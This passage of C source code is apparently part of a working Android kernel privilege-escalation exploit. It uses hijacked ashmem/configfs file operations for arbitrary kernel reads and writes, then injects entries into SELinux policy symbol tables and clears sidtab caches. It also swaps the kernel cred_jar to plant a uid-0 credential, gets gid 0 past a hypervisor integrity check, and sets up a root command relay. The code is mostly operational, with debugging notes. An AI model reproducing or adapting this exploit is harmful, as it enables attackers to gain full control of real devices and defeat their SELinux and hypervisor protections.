   * setcon apps -> the whole framework dies (observed: mt.plus unopenable,
   * system_server SIGKILL unrecoverable).  The pool bucket array is
   * read-only, so copy it into our page, prepend a node {name -> init's
   * type_datum} to its bucket, and redirect symtab[SYM_TYPES].table in the
   * fake policydb.  Buffer offsets are policydb+8; fake-VA = buffer+8
   * (SYM_TYPES table slot at buffer+0x60 => fake+0x68). */
  /* Empirical layout (ctxsym dump + disasm): symtab = {table@0, size@8,
   * nel@12, nprim@16}, SYM_TYPES base at buffer+0x60 (size=0x1000=4096,
   * nel=3823, nprim=3816).  fake-VA = buffer+8 => table slot at fake+0x68. */
  uint64_t st_table = 0;
  uint32_t st_size = 0;
  memcpy(&st_table, pdb + 0x60, 8);
  memcpy(&st_size, pdb + 0x68, 4);
  if ((st_table >> 48) != 0xffffULL || st_size < 64 ||
      st_size > 16384 || (st_size & (st_size - 1)) != 0) {
    /* layout guess missed: dump every (ptr, u32) pair in the symtab region
     * so the real {table,size} for SYM_TYPES can be picked from the log */
    for (uint32_t x = 0x40; x < 0x80; x += 4) {
      uint64_t v = 0;
      memcpy(&v, pdb + x, (x <= 0x78) ? 8 : 4);
      pr_info("ctxsym: pdb+0x%x = %016llx\n", x, (unsigned long long)v);
    }
  }
  int inj = ((st_table >> 48) == 0xffffULL) && st_size >= 64 &&
            st_size <= 16384 && (st_size & (st_size - 1)) == 0 &&
            st_size >= nprim;
  uint64_t tdatum = 0;
  if (inj) {
    uint32_t hi = 0;
    for (const char *p = "init"; *p; p++)
      hi = ((hi << 4) | (hi >> 28)) ^ (unsigned char)*p;
    uint32_t bi = hi & (st_size - 1);
    uint64_t node = 0;
    if (hvc_read_at(h, (uintptr_t)st_table + (uint64_t)bi * 8, &node,
                    8) == 0) {
      for (int hops = 0; hops < 64 && node; hops++) {
        uint64_t key = 0, data = 0, next = 0;
        char nm[16];
        memset(nm, 0, sizeof(nm));
        if (hvc_read_at(h, (uintptr_t)node, &key, 8) != 0 || !key ||
            hvc_read_at(h, (uintptr_t)node + 8, &data, 8) != 0 ||
            hvc_read_at(h, (uintptr_t)key, nm, 15) != 0) {
          break;
        }
        if (strcmp(nm, "init") == 0) {
          tdatum = data;
          break;
        }
        if (hvc_read_at(h, (uintptr_t)node + 0x10, &next, 8) != 0) {
          break;
        }
        node = next;
      }
    }
    if (!tdatum) {
      inj = 0;
    }
  }
  if (!inj) {
    pr_warning("hvc3: ctx symtab probe FAILED (table=%016llx size=%u "
               "datum=%016llx) -- keeping real names\n",
               (unsigned long long)st_table, st_size,
               (unsigned long long)tdatum);
    return;
  }
  uintptr_t bktva = owned[1]; /* full 32KB block for size*8 = 0x8000 */
  uintptr_t nodva = owned[0] + 0x7800; /* past vtn copy (ends 0x7740) */
  uint32_t hh = 0;
  for (const char *p = name; *p; p++)
    hh = ((hh << 4) | (hh >> 28)) ^ (unsigned char)*p;
  uint32_t bk = hh & (st_size - 1);
  /* hashtab chains are sorted ASCENDING by strcmp (symtab.c: insert walks
   * while cmp>0, search breaks at cmp<0).  Prepending blindly would shadow
   * every bucket-mate that sorts before `name` -> their string->sid starts
   * returning NULL (EINVAL at service/property checks).  Copy the whole
   * chain into our block with the new node merged in order. */
  uint64_t okey[16], odatum[16];
  int on = 0;
  uint64_t node = 0;
  hvc_read_at(h, (uintptr_t)st_table + (uint64_t)bk * 8, &node, 8);
  while (node && on < 16) {
    uint64_t key = 0, datum = 0, nxt = 0;
    if (hvc_read_at(h, (uintptr_t)node, &key, 8) != 0 ||
        hvc_read_at(h, (uintptr_t)node + 8, &datum, 8) != 0 ||
        hvc_read_at(h, (uintptr_t)node + 0x10, &nxt, 8) != 0) {
      on = 0;
      break;
    }
    okey[on] = key;
    odatum[on] = datum;
    on++;
    node = nxt;
  }
  if (!on) {
    pr_warning("hvc3: ctx bucket chain read failed -- real names\n");
    return;
  }
  int pos = on; /* merge position: first original key > name */
  for (int i = 0; i < on; i++) {
    char nm[40];
    memset(nm, 0, sizeof(nm));
    if (hvc_read_at(h, (uintptr_t)okey[i], nm, 39) != 0) {
      pos = -1;
      break;
    }
    if (strcmp(nm, name) > 0) {
      pos = i;
      break;
    }
  }
  if (pos < 0) {
    pr_warning("hvc3: ctx chain key read failed -- real names\n");
    return;
  }
  /* total nodes = on + 1; must fit the 0x7800..0x8000 tail of owned[0] */
  if (on + 1 > 53) {
    pr_warning("hvc3: ctx bucket chain too long (%d) -- real names\n", on);
    return;
  }
  static uint64_t btbuf[256];
  int bok = 1;
  for (uint32_t i = 0; i < st_size && bok; i += 256) {
    uint32_t n = (st_size - i > 256) ? 256 : st_size - i;
    if (hvc_read_at(h, (uintptr_t)st_table + (uint64_t)i * 8, btbuf,
                    (size_t)n * 8) != 0) {
      bok = 0;
      break;
    }
    if (bk >= i && bk < i + n) {
      btbuf[bk - i] = (uint64_t)nodva;
    }
    if (hvc_write_at(h, bktva + (uint64_t)i * 8, btbuf, (size_t)n * 8) != 0) {
      bok = 0;
      break;
    }
    static uint64_t vb[256];
    if (hvc_read_at(h, bktva + (uint64_t)i * 8, vb, (size_t)n * 8) != 0 ||
        memcmp(vb, btbuf, (size_t)n * 8) != 0) {
      bok = 0;
      break;
    }
  }
  if (!bok) {
    /* nothing references bktva yet (table not repointed) -> dead data, safe */
    pr_warning("hvc3: ctx symtab copy VERIFY FAIL at owned block %016llx "
               "-- keeping real names\n", (unsigned long long)owned[1]);
    return;
  }
  /* merged chain: [0..pos-1]=originals, pos=ours, [pos+1..]=rest */
  int nn = on + 1;
  unsigned char cbuf[54 * 24];
  memset(cbuf, 0, (size_t)nn * 24);
  uint64_t kv = (uint64_t)strva;
  for (int i = 0, j = 0; i < nn; i++) {
    uint64_t k, d, nx = (i + 1 < nn) ? (uint64_t)(nodva + (i + 1) * 24) : 0;
    if (i == pos) {
      k = kv;
      d = tdatum;
    } else {
      k = okey[j];
      d = odatum[j];
      j++;
    }
    memcpy(cbuf + i * 24 + 0, &k, 8);
    memcpy(cbuf + i * 24 + 8, &d, 8);
    memcpy(cbuf + i * 24 + 16, &nx, 8);
  }
  uint64_t nchk[54 * 3];
  if (hvc_write_at(h, nodva, cbuf, (size_t)nn * 24) != 0 ||
      hvc_read_at(h, nodva, nchk, (size_t)nn * 24) != 0 ||
      memcmp(nchk, cbuf, (size_t)nn * 24) != 0) {
    pr_warning("hvc3: ctx chain write/verify failed -- real names\n");
    return;
  }
  /* Persistence recheck: the held-page test races a new owner that took the
   * page but has not written it yet.  Wait a beat, then verify three anchors
   * (bucket head, chain head key, init array slot) still read back before
   * anything references them. */
  usleep(400000);
  uint64_t v1 = 0, v2 = 0, v3 = 0;
  uint32_t ai = init_type - 1;
  if (hvc_read_at(h, bktva + (uint64_t)bk * 8, &v1, 8) != 0 ||
      v1 != (uint64_t)nodva ||
      hvc_read_at(h, nodva, &v2, 8) != 0 ||
      v2 != (pos == 0 ? kv : okey[0]) ||
      hvc_read_at(h, tabva + (uint64_t)ai * 8, &v3, 8) != 0 ||
      v3 != (uint64_t)strva) {
    pr_warning("hvc3: ctx backing LOST on recheck (v1=%016llx v2=%016llx "
               "v3=%016llx) -- real names\n",
               (unsigned long long)v1, (unsigned long long)v2,
               (unsigned long long)v3);
    return;
  }
  uint64_t bt = (uint64_t)bktva;
  if (hvc_write_at(h, fake + 0x68, &bt, 8) != 0) {
    pr_warning("hvc3: ctx symtab repoint write failed -- real names\n");
    return;
  }
  /* --- end symtab injection --- */
  if (hvc_write_at(h, fake + 0xf8, &tv, 8) != 0) {
    pr_warning("hvc3: ctx array repoint write failed\n");
    return;
  }
  uint64_t rb = 0;
  hvc_read64(h, fake + 0xf8, &rb);
  pr_info("hvc3: ctx nprim=%u arr=%016llx tab=%016llx renamed=%d "
          "symtab size=%u bucket=%u@%016llx node=%016llx datum=%016llx\n",
          nprim, (unsigned long long)arr, (unsigned long long)tabva, renamed,
          st_size, bk, (unsigned long long)bktva, (unsigned long long)nodva,
          (unsigned long long)tdatum);
  if (rb != tv) {
    pr_warning("hvc3: ctx repoint verify mismatch\n");
    return;
  }
  /* sidtab_sid2str_get consults entry->cache (entry+0x50, DWARF) BEFORE
   * context_struct_to_string, so entries displayed pre-patch still return
   * the old string.  Zero the cache pointer of every entry whose type was
   * renamed: the next lookup recomputes through our array.  Safe: the old
   * cache block stays LRU-linked with parent->cache NULLed again on victim
   * eviction (sidtab_sid2str_put 0x108f73cc), no list corruption. */
  uint64_t sidtab = 0;
  memcpy(&sidtab, pdb + 0, 8); /* policy+0 = sidtab */
  int cleared = 0;
  if (sidtab && (sidtab >> 48) == 0xffffULL) {
    uint64_t roots[4] = {0};
    uintptr_t leaves[128];
    int n_leaves = 0;
    if (hvc_read_at(h, (uintptr_t)sidtab, roots, 32) == 0) {
      if (roots[1] && (roots[1] >> 48) == 0xffffULL) {
        static uint64_t ip[512];
        if (hvc_read_at(h, (uintptr_t)roots[1], ip, sizeof(ip)) == 0) {
          for (int i = 0; i < 512 && n_leaves < 128; i++) {
            if (ip[i] && (ip[i] >> 48) == 0xffffULL) {
              leaves[n_leaves++] = (uintptr_t)ip[i];
            }
          }
        }
      } else if (roots[0] && (roots[0] >> 48) == 0xffffULL) {
        leaves[n_leaves++] = (uintptr_t)roots[0];
      }
      unsigned char page[4096];
      uint64_t z = 0;
      for (int l = 0; l < n_leaves; l++) {
        if (hvc_read_at(h, leaves[l], page, sizeof(page)) != 0) {
          continue;
        }
        for (size_t off = 0; off + 0x68 <= sizeof(page); off += 0x68) {
          uint32_t esid = 0, etype = 0;
          memcpy(&esid, page + off, 4);
          memcpy(&etype, page + off + 0x10, 4);
          if (esid < 29 || esid > 20000) {
            continue;
          }
          for (int r = 0; r < nrt; r++) {
            if (rt[r] == etype) {
              if (hvc_write_at(h, leaves[l] + off + 0x50, &z, 8) == 0) {
                cleared++;
              }
              break;
            }
          }
        }
      }
    }
  }
  pr_success("hvc3: landing domains now display as \"u:r:%s:s0\" (caches cleared=%d)\n",
             name, cleared);
}

struct resolved_sids {
  uint32_t shell;
  uint32_t shell_exec;
  uint32_t toolbox_exec;
  uint32_t block_dev;
  uint32_t sys_data_root;
  uint32_t sys_data;
  uint32_t shell_data;
  uint32_t tmpfs;
  uint32_t sys_file;
  uint32_t vendor_file;
  uint32_t init_type;   /* policydb type ID of sid 73 (u:r:init:s0) */
};

static int scan_sidtab(int fd, struct resolved_sids *res) {
  memset(res, 0, sizeof(*res));

  /* Touch /system/bin/sh and toybox so erofs triggers inode_doinit and inserts shell_exec/toolbox_exec into sidtab */
  int sf = open("/system/bin/sh", O_RDONLY);
  if (sf >= 0) close(sf);
  int tb = open("/system/bin/toybox", O_RDONLY);
  if (tb >= 0) close(tb);

  uintptr_t state = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
  uint64_t policy = 0;
  if (configfs_read_once(fd, state + SELINUX_POLICY_OFF, &policy, 8) != 8 ||
      (policy >> 48) != 0xffffULL) {
    pr_warning("rootsvc: failed to read selinux_policy\n");
    return 0;
  }
  uint64_t sidtab = 0;
  if (configfs_read_once(fd, (uintptr_t)policy, &sidtab, 8) != 8 ||
      (sidtab >> 48) != 0xffffULL) {
    pr_warning("rootsvc: failed to read sidtab\n");
    return 0;
  }

  uint64_t roots[4] = {0};
  configfs_read_once(fd, (uintptr_t)sidtab, roots, sizeof(roots));
  pr_info("rootsvc: sidtab roots=%016llx %016llx %016llx %016llx\n",
          (unsigned long long)roots[0], (unsigned long long)roots[1],
          (unsigned long long)roots[2], (unsigned long long)roots[3]);

  /* Collect leaf page addresses */
  uintptr_t leaves[128];
  int n_leaves = 0;

  if (roots[1] && (roots[1] >> 48) == 0xffffULL) {
    /* Level 1 inner node: array of 512 pointers to leaf pages */
    uint64_t in_ptrs[512];
    ssize_t rd = configfs_read_once(fd, (uintptr_t)roots[1], in_ptrs, sizeof(in_ptrs));
    if (rd > 0) {
      int count = (int)(rd / 8);
      for (int i = 0; i < count && n_leaves < 128; i++) {
        if (in_ptrs[i] && (in_ptrs[i] >> 48) == 0xffffULL) {
          leaves[n_leaves++] = (uintptr_t)in_ptrs[i];
        }
      }
    }
  } else if (roots[0] && (roots[0] >> 48) == 0xffffULL) {
    leaves[n_leaves++] = (uintptr_t)roots[0];
  }

  pr_info("rootsvc: sidtab discovered %d leaf pages\n", n_leaves);

  /* Scan leaf pages */
  for (int l = 0; l < n_leaves; l++) {
    unsigned char page[4096];
    if (configfs_read_once(fd, leaves[l], page, sizeof(page)) != (ssize_t)sizeof(page)) {
      continue;
    }

    /* Detect stride: find distance between consecutive SIDs if possible, default 104 */
    size_t stride = 104;
    for (size_t off = 0; off + 208 <= sizeof(page); off += 8) {
      uint32_t s1 = 0, s2 = 0;
      memcpy(&s1, page + off, 4);
      memcpy(&s2, page + off + 104, 4);
      if (s1 >= 28 && s1 < 5000 && s2 == s1 + 1) {
        stride = 104;
        break;
      }
      memcpy(&s2, page + off + 96, 4);
      if (s1 >= 28 && s1 < 5000 && s2 == s1 + 1) {
        stride = 96;
        break;
      }
      memcpy(&s2, page + off + 112, 4);
      if (s1 >= 28 && s1 < 5000 && s2 == s1 + 1) {
        stride = 112;
        break;
      }
    }

    for (size_t off = 0; off + 20 <= sizeof(page); off += stride) {
      uint32_t sid = 0, type = 0;
      memcpy(&sid, page + off, 4);
      memcpy(&type, page + off + 16, 4);
      if (sid < 28 || sid > 10000) {
        continue;
      }
      if (sid == 73 && type) {
        res->init_type = type;   /* u:r:init:s0 -> type ID for permissive_map */
      }
      switch (type) {
        case 235:  /* block_device */
          if (!res->block_dev) res->block_dev = sid;
          break;
        case 449:  /* tmpfs */
          if (!res->tmpfs) res->tmpfs = sid;
          break;
        case 475:  /* system_file */
          if (!res->sys_file) res->sys_file = sid;
          break;
        case 498:  /* vendor_file */
          if (!res->vendor_file) res->vendor_file = sid;
          break;
        case 526:  /* system_data_root_file */
          if (!res->sys_data_root) res->sys_data_root = sid;
          break;
        case 527:  /* system_data_file */
          if (!res->sys_data) res->sys_data = sid;
          break;
        case 550:  /* shell_data_file */
          if (!res->shell_data) res->shell_data = sid;
          break;
        case 1386: /* shell */
          if (!res->shell) res->shell = sid;
          break;
        case 1387: /* shell_exec */
          if (!res->shell_exec) res->shell_exec = sid;
          break;
        case 1408: /* toolbox_exec */
          if (!res->toolbox_exec) res->toolbox_exec = sid;
          break;
      }
    }
  }

  pr_success("rootsvc: sidtab scan: shell=%u shell_exec=%u block=%u data_root=%u data=%u tmpfs=%u sys=%u vendor=%u\n",
             res->shell, res->shell_exec, res->block_dev, res->sys_data_root, res->sys_data, res->tmpfs, res->sys_file, res->vendor_file);
  return res->shell > 0;
}

int try_cfi_stage(void) {
  cfi_attempts++;
  if (!kaslr_done) {
    /* Without the runtime image base every write target is a guess; a wrong
     * 8-byte write into .data can wedge the device. */
    cfi_last_step = 12;
    cfi_last_errno = 0;
    return 0;
  }
  int fd = open_ashmem_device();
  int dirty = 0;
  int can_read_back = 0;
  /* pread==0 is real-ashmem read_iter EOF: misc.fops was NEVER hijacked, so
   * there is nothing to restore and the boot is safe to retry.  Only a
   * hijacked-but-wrong table (ret>0 mismatch / ret<0) needs restore+poison. */
  int not_hijacked = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }

  uintptr_t misc_fops = canon_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(
      fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    pr_warning("cfi misc_fops mismatch ret=%zd target=%016zx "
               "read=%016llx want=%016zx errno=%d\n",
               pre_rb, misc_fops, (unsigned long long)pre_fops,
               fake_fops, errno);
    fops_before = pre_fops;
    not_hijacked = (pre_rb == 0);
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  /* exp64 rb-write collateral: fake_fops.llseek (+0x08, the "parent" rb
   * node's rb_right during the one-child erase) now holds the write target
   * address, so a lseek() on an ashmem fd would branch into .data.  Repair it
   * through the intact .write slot.  Best-effort only: the read-back can fail
   * on kernels where the forged configfs_buffer layout differs, and the real
   * verification of both primitives is the CFI read below. */
  if (!repair_fake_fops_llseek(fd)) {
    pr_warning("cfi llseek repair incomplete (continuing)\n");
    cfi_last_step = 2;
    cfi_last_errno = errno;
  }

  can_read_back = 1;

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  pr_info("cfi step: restore misc_fops=%016zx <- %016llx\n", misc_fops,
          (unsigned long long)original_fops);
  ssize_t restore = configfs_write_once(
      fd, misc_fops, &original_fops, sizeof(original_fops));
  pr_info("cfi step: restore done ret=%zd errno=%d\n", restore, errno);
  cfi_restore_ret = restore;
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  if (rb != (ssize_t)sizeof(before) || before != original_fops) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  pr_info("cfi step: slide boot_id restore\n");
  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!kaslr_done) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

  /* Live verification of init_task and task_struct offsets from bootunpack */
  {
    uintptr_t it = canon_addr(INIT_TASK);
    char comm[16];
    memset(comm, 0, sizeof(comm));
    configfs_read_once(fd, it + TS_COMM_OFF, comm, sizeof(comm) - 1);

    uint32_t pid_tgid[2] = {0xdead, 0xdead};
    configfs_read_once(fd, it + TS_PID_OFF, pid_tgid, sizeof(pid_tgid));

    uint64_t creds[2] = {0, 0};
    configfs_read_once(fd, it + TS_REAL_CRED_OFF, creds, sizeof(creds));

    uint64_t tasks_ptrs[2] = {0, 0};
    configfs_read_once(fd, it + TS_TASKS_OFF, tasks_ptrs, sizeof(tasks_ptrs));

    pr_success("[ADB_VERIFY] init_task @ %016zx: comm=\"%s\" pid=%u tgid=%u\n",
               it, comm, pid_tgid[0], pid_tgid[1]);
    pr_success("[ADB_VERIFY] real_cred=%016llx cred=%016llx (expected init_cred=%016zx)\n",
               (unsigned long long)creds[0], (unsigned long long)creds[1],
               canon_addr(INIT_CRED));
    pr_success("[ADB_VERIFY] tasks.next=%016llx tasks.prev=%016llx (self_init_task+0x538=%016zx)\n",
               (unsigned long long)tasks_ptrs[0], (unsigned long long)tasks_ptrs[1],
               it + TS_TASKS_OFF);
  }

  /* DIAG_READ: live-verify the usercopy switches and cred_jar geometry using
   * the still-hijacked ashmem fd (misc_fops already restored, so exiting here
   * leaves no dangling fops).  Stops before any cred takeover / hvc / pipe. */
  if (getenv("DIAG_READ")) {
    uintptr_t fb = canon_addr(KIMAGE_TEXT_BASE + 0x26204ccULL);
    uintptr_t pw = canon_addr(KIMAGE_TEXT_BASE + 0x3482de4ULL);
    /* NB: bypass_usercopy_checks (+0x126206b8) is __ro_after_init/PRMEM and
     * NOT readable via configfs (translation fault); do not touch it here. */
    uintptr_t ms = canon_addr(KIMAGE_TEXT_BASE + 0x2620378ULL);
    uintptr_t vb = canon_addr(KIMAGE_TEXT_BASE + 0x3c7e810ULL);
    uintptr_t cj = canon_addr(KIMAGE_TEXT_BASE + 0x3c846d0ULL);
    uintptr_t pc = canon_addr(KIMAGE_TEXT_BASE + 0x34835f0ULL);
    uint32_t fb_v = 0, pw_v = 0;
    uint64_t ms_v = 0, vb_v = 0, jar = 0;
    configfs_read_once(fd, fb, &fb_v, 4);
    configfs_read_once(fd, pw, &pw_v, 4);
    configfs_read_once(fd, ms, &ms_v, 8);
    configfs_read_once(fd, vb, &vb_v, 8);
    configfs_read_once(fd, cj, &jar, 8);
    pr_success("[DIAG] usercopy_fallback=%u panic_on_warn=%u "
               "memstart=%016llx vabits=%llu cred_jar=%016llx\n",
               fb_v, pw_v,
               (unsigned long long)ms_v, (unsigned long long)vb_v,
               (unsigned long long)jar);
    uint64_t poff[8] = {0};
    configfs_read_once(fd, pc, poff, sizeof(poff));
    for (int i = 0; i < 8; i++)
      pr_success("[DIAG] per_cpu_offset[%d]=%016llx\n", i,
                 (unsigned long long)poff[i]);
    /* DIAG_PIPE (pipe-write whitelist / per-CPU freelist) was tried and
     * REMOVED: establishing pipe phys-r/w requires reading struct page /
     * vmemmap through configfs, which faults on WLZ.  Not viable here. */
    pr_success("[DIAG] done; exiting before cred takeover\n");
    fflush(stdout);
    _exit(0);
  }

  /* FAKEFORK3: enroll the worker's own HKIP bit through the legitimate
   * unshare(CLONE_NEWUSER) commit path, while hijacking cred_jar so that
   * commit installs a cred at our known VA (fobj).  The parent then patches
   * fobj back to init_user_ns + uid 0, and the worker forks the executor.
   *
   * Why: hkip_set_bit() BUGs when the EL2 HVC refuses; the HVC for a *child*
   * pid during fork appears to be refused while the caller's own bit is still
   * false.  unshare's commit_creds() sets cap_permitted=CAP_FULL_SET and
   * calls hkip_update_xid_root() on the CURRENT pid, which is the same
   * operation that `toybox unshare -U` performs successfully on this device.
   */
  const char *env_fk3 = getenv("FAKEFORK3");
  int run_fk3 = (!env_fk3 || strcmp(env_fk3, "0") != 0);
  if (run_fk3) {
    setvbuf(stdout, NULL, _IONBF, 0);
    pr_info("rootsvc: stage enter\n");
    const char *env_svc = getenv("ROOTSVC");
    int svc_mode = (!env_svc || strcmp(env_svc, "0") != 0);
    struct sid_probe_shm {
      volatile uint32_t go;
      volatile uint32_t svc_go;
      volatile uint32_t relay_ready;
      /* Set by the parent once policydb->permissive_map carries the init
       * domain's bit: from then on the init-domain relay may read the
       * shell_data_file su.cmd channel and execve /system/bin/sh for real. */
      volatile uint32_t perm_ok;
      /* Parent stashes the inherited security blob here
       * (user memory, so it never depends on the kernel-page primitive), the
       * worker reports its setresgid/recommit outcome back for the log. */
      volatile uint64_t gid0_orig_sec;
      volatile uint32_t gid0_stage;
      volatile int32_t gid0_sg;
      volatile int32_t gid0_gr;
      volatile int32_t gid0_rs;
      volatile uint32_t gid0_uid;
      volatile uint32_t gid0_gid;
      /* Two-phase cred_jar hand-off (parent drives configfs, worker syscalls). */
      volatile uint32_t gid_r1;
      volatile uint32_t gid_r1_done;
      volatile uint32_t gid_r2;
      volatile uint32_t gid_r2_done;
      volatile uint32_t cmd_seq;
      volatile uint32_t out_done;
      volatile uint32_t out_len;
      volatile int32_t exit_status;
      volatile char cmd[512];
      volatile unsigned char out[2048];
      /* worker -> shell relay file bridge (for block-device reads that the
       * privileged worker can open but whose destination label it cannot
       * write, e.g. /data/local/tmp).  blob_off == 0xffffffff opens/truncates
       * blob_name, 0xfffffffd closes; otherwise pwrite(blob_off). */
      volatile uint32_t blob_req;
      volatile uint32_t blob_done;
      volatile uint32_t blob_off;
      volatile uint32_t blob_len;
      volatile int32_t blob_err;
      volatile char blob_name[128];
      volatile unsigned char blob_data[2048];
      /* worker -> shell relay command runner: arbitrary shell lines run in the
       * relay (uid 0, u:r:shell:s0) because the init worker cannot exec
       * /system/bin/sh. */
      volatile uint32_t run_req;
      volatile uint32_t run_done;
      volatile int32_t run_rc;
      volatile uint32_t run_len;
      volatile char run_cmd[512];
      volatile unsigned char run_out[2048];
    };
    struct sid_probe_shm *pshm = NULL;
    if (svc_mode) {
      pshm = mmap(NULL, 16384, PROT_READ | PROT_WRITE,
                  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
      if (pshm == MAP_FAILED) {
        pshm = NULL;
      } else {
        memset((void *)pshm, 0, sizeof(*pshm));
      }
      signal(SIGPIPE, SIG_IGN);
    }
    struct fk3_ready {
      uint32_t stage;
      int32_t pid;
      int32_t ur_ret;
      int32_t ur_errno;
    };
    int pw[2] = {-1, -1};
    int pg[2] = {-1, -1};
    if (pipe(pw) != 0 || pipe(pg) != 0) {
      pw[0] = pw[1] = pg[0] = pg[1] = -1;
    }
    errno = 0;
    pid_t w = fork();
    int fork_errno = errno;
    if (w == 0) {
      if (pw[0] >= 0) {
        close(pw[0]);
      }
      if (pg[1] >= 0) {
        close(pg[1]);
      }
      /* Pin to the same CPU the parent uses: the fake kmem_cache's cpu_slab
       * is a per-cpu pointer computed from *this* cpu's __per_cpu_offset, so a
       * mismatch makes kmem_cache_alloc() walk a bogus slab and panic. */
      cpu_set_t s0;
      CPU_ZERO(&s0);
      CPU_SET(CORE, &s0);
      sched_setaffinity(0, sizeof(s0), &s0);
      unsigned c0 = (unsigned)CORE;
      syscall(SYS_getcpu, &c0, NULL, NULL);

      uint64_t poff = 0;
      configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + c0 * 8, &poff,
                         sizeof(poff));
      uint64_t real_jar = 0;
      ssize_t jr = configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar,
                                      sizeof(real_jar));
      uintptr_t fcache = page_base + 0x2000;
      uintptr_t fcpu = page_base + 0x2100;
      uintptr_t fobj = page_base + 0x2200;
      pr_info("fk3: worker=%d poff=%016llx real_jar=%016llx jr=%zd fobj=%016zx\n",
              (int)getpid(), (unsigned long long)poff,
              (unsigned long long)real_jar, jr, fobj);
      fsync(1);

      long ur = -1;
      int ue = 0;
      if (jr == 8 && (real_jar >> 48) == 0xffffULL) {
        unsigned char cb[0x100];
        memset(cb, 0, sizeof(cb));
        put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
        put32(cb, 0x1c, 0xa8);
        for (size_t o = 0; o < sizeof(cb); o += 0x38) {
          size_t n = sizeof(cb) - o;
          if (n > 0x38) {
            n = 0x38;
          }
          configfs_write_once(fd, fcache + o, cb + o, n);
        }
        unsigned char ub[0x18];
        memset(ub, 0, sizeof(ub));
        put64(ub, 0x00, fobj);
        put64(ub, 0x10, fcpu);
        configfs_write_once(fd, fcpu, ub, sizeof(ub));
        uint64_t enc = __builtin_bswap64((uint64_t)fobj);
        configfs_write_once(fd, fobj, &enc, sizeof(enc));
        uint64_t fake_jar = fcache;
        /* CRITICAL: no syscall/log/fsync between the swap and the restore.
         * A foreign thread allocating a cred (hwid.core) inside this window
         * walks the fake cpu_slab from another CPU -> freelist poison ->
         * kmem_cache_alloc Oops.  Keep the window minimal. */
        ssize_t sw = configfs_write_once(fd, canon_addr(CRED_JAR_SYM),
                                         &fake_jar, sizeof(fake_jar));
        errno = 0;
        ur = syscall(SYS_unshare, 0x10000000 /* CLONE_NEWUSER */);
        ue = errno;
        configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &real_jar,
                            sizeof(real_jar));
        pr_info("fk3: fake jar swap=%zd unshare=%ld errno=%d uid=%u "
                "(real_jar restored)\n", sw, ur, ue, getuid());
        fsync(1);
      }

      struct fk3_ready rr;
      memset(&rr, 0, sizeof(rr));
      rr.stage = 1;
      rr.pid = (int32_t)getpid();
      rr.ur_ret = (int32_t)ur;
      rr.ur_errno = ue;
      if (pw[1] >= 0) {
        ssize_t rw = write(pw[1], &rr, sizeof(rr));
        (void)rw;
      }
      char go = 'G';
      if (svc_mode && pshm) {
        /* Wait until the parent has installed the uid-0 cred into fobj.
         * Forking the relay earlier makes it inherit a private copy of the
         * pre-patch cred (uid 65534) — that is why whoami used to report
         * overflowuid. */
        while (!pshm->go) {
          usleep(1000);
        }
        /* Fork the shell-SID relay first so the unprivileged channel survives
         * whatever the gid probe below does. */
        pr_info("fk3: worker go uid=%u gid=%u, forking relay\n", getuid(),
                getgid());
        fsync(1);
        {
          /* Real gid-0 root through the *legitimate* HKIP update path.
           *
           * HKIP only rejects checks when the per-pid bit is clear, and
           * commit_creds() calls hkip_update_xid_root(), which programs that
           * bit through HVC (critdata.c:140-156).  The EL2 handler has no
           * caller-privilege check, as every kernel thread being born with
           * gid 0 proves.  Our uid bit was already set by the FakeFork3
           * unshare commit and hkip_check_xid_root() short-circuits on uid,
           * so one setresgid(0) inside the SVC_SID window flips the gid bit.
           *
           * We then put the original (shell) security pointer back so the
           * relay can still exec /system/bin/sh, and commit once more
           * (setresuid(0) with unchanged ids needs no capability) so the
           * relay inherits uid=0 gid=0 with the gid bit already set.  No
           * ROP chain and no struct-page primitive are involved. */
          for (int t = 0; t < 1000 && pshm && !pshm->svc_go; t++) {
            usleep(5000);
          }
          uint64_t orig_sec = 0;
          if (pshm) {
            orig_sec = pshm->gid0_orig_sec;
          } else {
            configfs_read_once(fd, page_base + 0x2600, &orig_sec, 8);
          }
          errno = 0;
          int sg = setresgid(0, 0, 0);
          int sge = errno;
          /* Keep the shell (2000) supplementary group, otherwise gid 0 makes
           * the relay "other" on /data/local/tmp (shell:shell 0771) and it
           * loses write access there.  Must happen now: the cred_jar is still
           * the real cache (a commit during the takeover window would alias
           * new/old onto fobj), and this init domain still has CAP_SETGID. */
          gid_t grps[3] = {0, 1000, 2000};
          errno = 0;
          int gr = setgroups(3, grps);
          int gre = errno;

          if (pshm) {
            pshm->gid0_sg = sg;
